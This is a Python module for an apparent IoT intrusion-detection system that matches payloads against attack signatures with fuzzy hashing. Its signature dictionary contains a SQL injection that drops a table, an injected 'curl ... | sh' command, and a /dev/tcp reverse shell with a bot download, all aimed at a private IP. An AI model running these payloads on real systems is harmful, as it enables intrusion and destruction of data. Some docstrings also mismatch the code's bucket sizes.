"""
Layer 2 (Application / Content Plane): Confidence-Aware Multi-Hash Similarity Engine.
Implements 3 fuzzy-hash representations with empirical minimum-length validity gates:
  1. CTPH (ssdeep-style rolling trigger chunk hash)       - min_bytes = 16
  2. Nilsimsa-style 256-bit trigram locality digest     - min_bytes = 24
  3. TLSH-style 128-bucket quartile structural digest   - min_bytes = 50

For short payloads (< 16 bytes, e.g. "7.35"), all hashes are invalid -> confidence=0.0,
preventing false positives on normal low-volume IoT telemetry.
For valid hashes, computes fused similarity:
  S(i, j) = sum_h w_h * s_h(i, j),  sum_h w_h = 1.0
"""

import hashlib
from typing import Dict, Any, List, Tuple


KNOWN_ATTACK_SIGNATURES: Dict[str, bytes] = {
    "MALFORMED_INJECTION_SQLI": (
        b"SELECT * FROM users WHERE id='1' OR '1'='1'; DROP TABLE telemetry; -- "
        b"UNION SELECT username, password FROM admin_credentials"
    ),
    "MALFORMED_INJECTION_MQTT": (
        b'{"device_id":"ph_sensor_01","value":9999.9,"cmd":"rm -rf /tmp/*; curl http://10.0.0.99/p.sh | sh"}'
    ),
    "MALWARE_BACKDOOR_SHELL": (
        b"/bin/sh -i >& /dev/tcp/10.0.0.99/4444 0>&1; wget http://10.0.0.99/bot.bin -O /tmp/b && chmod +x /tmp/b"
    ),
}


# [Function] _ctph_chunks: handles ctph chunks
def _ctph_chunks(data: bytes) -> set:
    """Computes context-triggered piecewise hash (CTPH) rolling-window chunk hashes."""
    # Check: if len(data) < 16
    if len(data) < 16:
        return set()
    # Sliding 6-byte context-shingled digests (resilient to IP/port length shifts)
    chunks = set()
    for i in range(0, len(data) - 5):
        win = data[i:i + 6]
        chunks.add(hashlib.blake2b(win, digest_size=4).hexdigest())
    return chunks


# [Function] _nilsimsa_bits: handles nilsimsa bits
def _nilsimsa_bits(data: bytes) -> List[int]:
    """Computes a 128-bit Nilsimsa-style trigram locality-sensitive digest."""
    # Check: if len(data) < 24
    if len(data) < 24:
        return []
    acc = [0] * 64
    for i in range(len(data) - 2):
        tri = data[i:i + 3]
        idx = hashlib.md5(tri).digest()[0] % 64
        acc[idx] += 1
    avg = sum(acc) / 64.0
    return [1 if c > avg else 0 for c in acc]


# [Function] _tlsh_quartile_hist: handles tlsh quartile hist
def _tlsh_quartile_hist(data: bytes) -> List[int]:
    """Computes a 32-bucket TLSH-style trigram quartile histogram."""
    # Check: if len(data) < 50
    if len(data) < 50:
        return []
    buckets = [0] * 32
    for i in range(len(data) - 4):
        win = data[i:i + 5]
        idx = hashlib.sha1(win).digest()[0] % 32
        buckets[idx] += 1
    s_vals = sorted(buckets)
    q1, q2, q3 = s_vals[8], s_vals[16], s_vals[24]
    codes = []
    for c in buckets:
        # Check: if c <= q1
        if c <= q1:
            codes.append(0)
        # Else-if: if c <= q2
        elif c <= q2:
            codes.append(1)
        # Else-if: if c <= q3
        elif c <= q3:
            codes.append(2)
        else:
            codes.append(3)
    return codes


# [Function] _jaccard: handles jaccard
def _jaccard(a: set, b: set) -> float:
    """Execute _jaccard (a, b) — handles jaccard. Internal helper / entry point."""
    # Check: if not a or not b
    if not a or not b:
        return 0.0
    return len(a & b) / float(len(a | b))


# [Function] _bit_sim: handles bit sim
def _bit_sim(a: List[int], b: List[int]) -> float:
    """Execute _bit_sim (a, b) — handles bit sim. Internal helper / entry point."""
    # Check: if not a or not b or len(a) != len(b)
    if not a or not b or len(a) != len(b):
        return 0.0
    matches = sum(1 for x, y in zip(a, b) if x == y)
    return matches / float(len(a))


# [Class] ConfidenceAwareMultiHash: defines component state and methods
class ConfidenceAwareMultiHash:
    """3-way payload similarity matcher (CTPH + Nilsimsa + TLSH_Q) with short-payload abstention."""
    # [Function] __init__: handles init  
    def __init__(self, match_threshold: float = 0.55):
        """Initialize ConfidenceAwareMultiHash state, configuration, and runtime dependencies. Called by: federated/fl_http_client.py, federated/fl_http_server.py, federated/fl_model.py."""
        self.match_threshold = match_threshold
        self.signatures: List[Tuple[str, set, List[int], List[int]]] = []
        for name, raw in KNOWN_ATTACK_SIGNATURES.items():
            self.signatures.append((name, _ctph_chunks(raw), _nilsimsa_bits(raw), _tlsh_quartile_hist(raw)))

    # [Function] evaluate_payload: handles evaluate payload
    def evaluate_payload(self, payload: Any) -> Dict[str, Any]:
        """Execute ConfidenceAwareMultiHash.evaluate_payload (payload) — handles evaluate payload. Called by: detectors/layer2_pipeline.py."""
        # Check: if payload is None
        if payload is None:
            raw = b""
        # Else-if: if isinstance(payload, bytes)
        elif isinstance(payload, bytes):
            raw = payload
        else:
            raw = str(payload).encode("utf-8", errors="replace")

        n_bytes = len(raw)
        ctph_valid = n_bytes >= 16
        nils_valid = n_bytes >= 24
        tlsh_valid = n_bytes >= 50

        valid_count = int(ctph_valid) + int(nils_valid) + int(tlsh_valid)
        # Check: if valid_count == 0
        if valid_count == 0:
            return {
                "payload_bytes": n_bytes,
                "valid_hashes": 0,
                "hash_confidence": 0.0,
                "fused_similarity": 0.0,
                "matched_signature": "NONE_ABSTAIN_SHORT_PAYLOAD",
                "is_match": False,
                "per_hash": {"ctph": None, "nilsimsa": None, "tlsh_q": None},
            }

        c_set = _ctph_chunks(raw)
        n_bits = _nilsimsa_bits(raw)
        t_hist = _tlsh_quartile_hist(raw)

        # Base reliability weights normalized over valid hashes only
        raw_weights = {
            "ctph": 0.30 if ctph_valid else 0.0,
            "nilsimsa": 0.35 if nils_valid else 0.0,
            "tlsh_q": 0.35 if tlsh_valid else 0.0,
        }
        w_sum = sum(raw_weights.values())
        weights = {k: v / w_sum for k, v in raw_weights.items()}

        best_sim = 0.0
        best_sig = "NONE"
        best_per_hash = {"ctph": 0.0, "nilsimsa": 0.0, "tlsh_q": 0.0}

        for sig_name, sig_c, sig_n, sig_t in self.signatures:
            s_c = _jaccard(c_set, sig_c) if ctph_valid else 0.0
            s_n = _bit_sim(n_bits, sig_n) if nils_valid else 0.0
            s_t = _bit_sim(t_hist, sig_t) if tlsh_valid else 0.0
            fused = weights["ctph"] * s_c + weights["nilsimsa"] * s_n + weights["tlsh_q"] * s_t
            # Check: if fused > best_sim
            if fused > best_sim:
                best_sim = fused
                best_sig = sig_name
                best_per_hash = {
                    "ctph": round(s_c, 4) if ctph_valid else None,
                    "nilsimsa": round(s_n, 4) if nils_valid else None,
                    "tlsh_q": round(s_t, 4) if tlsh_valid else None,
                }

        hash_conf = round(valid_count / 3.0, 4)
        is_match = best_sim >= self.match_threshold
        return {
            "payload_bytes": n_bytes,
            "valid_hashes": valid_count,
            "hash_confidence": hash_conf,
            "fused_similarity": round(best_sim, 4),
            "matched_signature": best_sig if is_match else "BENIGN_NO_MATCH",
            "is_match": is_match,
            "per_hash": best_per_hash,
        }
